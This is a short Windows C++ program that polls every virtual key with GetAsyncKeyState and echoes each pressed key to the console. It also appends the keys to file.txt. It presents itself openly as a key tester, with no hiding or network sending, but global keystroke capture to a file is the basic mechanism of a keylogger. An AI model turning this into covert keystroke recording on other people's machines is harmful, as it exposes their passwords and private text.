#include <windows.h>
#include <iostream>
#include <conio.h>
#include <fstream>

using namespace std;

int main() {
    ofstream file("file.txt", ios::app);  // Use append mode

    if (!file.is_open()) {
        cerr << "Error opening the file" << endl;
        return 1;
    }

    cout << "Please enter your keys to know which are they" << endl;

    while (true) {
        for (int i = 0; i < 256; ++i) {
            if (i == VK_ESCAPE && (GetAsyncKeyState(i) & 0x8000)) {
                system("cls");
                continue;
            }

            if (GetAsyncKeyState(i) & 0x8000) {
                char keychar = static_cast<char>(i);
                cout << "Pressed key: " << keychar << endl;
                file << keychar;
                file.flush();  // Ensures immediate write to file
                Sleep(100);    // Small delay to prevent repeated logging
            }
        }

        Sleep(70);
    }

    file.close();  // Close after loop ends (though unreachable in this infinite loop)
    return 0;
}
